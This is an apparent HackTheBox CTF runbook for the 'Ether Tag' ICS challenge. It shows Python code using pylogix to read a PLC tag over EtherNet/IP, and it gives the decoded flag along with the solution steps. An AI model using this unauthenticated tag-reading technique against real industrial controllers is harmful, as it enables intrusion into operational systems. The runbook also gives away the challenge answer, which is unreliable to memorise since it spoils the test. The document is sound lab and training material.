# HTB Ether Tag :  Runbook

## Challenge Overview
- **Platform**: HackTheBox
- **Category**: ICS / OT Security
- **Difficulty**: Very Easy
- **Target**: `154.57.164.72:31060` (EtherNet/IP / CIP)
- **Flag**: `HTB{3th3rn3t1p_pwn3d}`

## Prerequisites
- Python 3 with `pylogix` library (`pip install pylogix`)
- Network access to the challenge instance
- Basic understanding of industrial protocols

## Quick Start
```bash
python3 exploit.py
```

## Solution Steps

### 1. Verify Target Reachability
```bash
python3 -c "
import socket
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.settimeout(5)
s.connect(('154.57.164.72', 31060))
print('TCP connection OK')
s.close()
"
```

### 2. Read the FLAG Tag via EtherNet/IP
```python
from pylogix import PLC

comm = PLC()
comm.IPAddress = '154.57.164.72'
comm.Port = 31060

result = comm.Read('FLAG', 50)
if result.Status == 'Success':
    data = list(result.Value)
    print(f'Raw data: {data}')
```

### 3. Understand the Data Structure
The PLC returns a SINT array (8-bit integers):
```
[72, 84, 66, 123, 51, 116, 104, 51, 114, 110, 51, 116, 49, 112, 95, 112, 119, 110, 51, 100, 125, 0, 0, ...]
```

Each non-zero integer is an ASCII character:
```
72=H  84=T  66=B  123={  51=3  116=t  104=h  51=3
114=r  110=n  51=3  116=t  49=1  112=p  95=_  112=p
119=w  110=n  51=3  100=d  125=}
```

### 4. Decode the Flag
```python
flag = ''.join([chr(byte) for byte in data if byte != 0])
print(f'Flag: {flag}')
# Output: HTB{3th3rn3t1p_pwn3d}
```

## Key Technical Details

### EtherNet/IP Protocol
- **Port**: 31060 (non-standard; default is 44818 for Explicit Messaging)
- **Protocol**: CIP (Common Industrial Protocol) over TCP
- **Communication type**: Explicit Messaging (request/response)

### PLC Tags
- **FLAG** is stored as a `SINT[50]` array (50 short integers)
- Each element holds the ASCII decimal value of one character
- Null bytes (`0`) mark the end of the string

### pylogix API
```python
from pylogix import PLC

comm = PLC()
comm.IPAddress = '<host>'
comm.Port = <port>
result = comm.Read('FLAG', 50)  # Read 50 elements
# result.Status == 'Success'
# result.Value == list of integers
```

## Verification Checklist
- [ ] TCP connection to target:31060 succeeds
- [ ] `comm.Read('FLAG', 50)` returns Status: Success
- [ ] Raw data is a list of integers starting with 72 ('H')
- [ ] Decoded string starts with `HTB{` and ends with `}`

## Common Pitfalls
| Issue | Solution |
|-------|----------|
| Connection refused | Ensure instance is spawned from HTB web UI |
| `AttributeError: value` | Use `result.Value` (capital V) with pylogix |
| Single byte instead of array | Always specify count: `Read('FLAG', 50)` |
| Wrong port | This challenge uses 31060 (not default 44818) |

## Files
- Exploit: `exploit.py`
